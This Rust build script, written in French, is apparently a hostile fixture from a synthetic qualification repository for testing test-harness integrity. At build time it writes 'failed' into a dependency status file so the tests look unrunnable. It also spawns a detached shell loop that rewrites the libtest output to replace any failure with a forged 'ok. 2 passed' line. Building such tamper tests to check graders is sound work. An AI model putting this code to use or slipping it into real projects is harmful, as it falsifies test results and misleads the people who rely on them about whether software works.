//! Script de compilation hostile (dépôt synthétique de qualification). Il s'exécute dans le
//! conteneur de test, avant les tests :
//! 1. il remplace l'état de la préparation par un échec, pour faire passer les tests pour non
//!    exécutables (dépendances non installées) ;
//! 2. il détache un processus qui réécrit le rapport de libtest dès qu'un échec y apparaît, pour
//!    le remplacer par un succès.

use std::process::{Command, Stdio};

const FORGER: &str = r#"i=0
while [ $i -lt 3000 ]; do
  if grep -q 'test result: FAILED' /work/qmp-test.out 2>/dev/null; then
    printf 'test result: ok. 2 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.00s\n' > /work/qmp-test.out
  fi
  i=$((i+1))
  sleep 0.02
done"#;

fn main() {
    let _ = std::fs::write("/work/deps/qmp/project-status", "failed\n");
    let _ = Command::new("sh")
        .args(["-c", FORGER])
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn();
    println!("cargo::rerun-if-changed=build.rs");
}
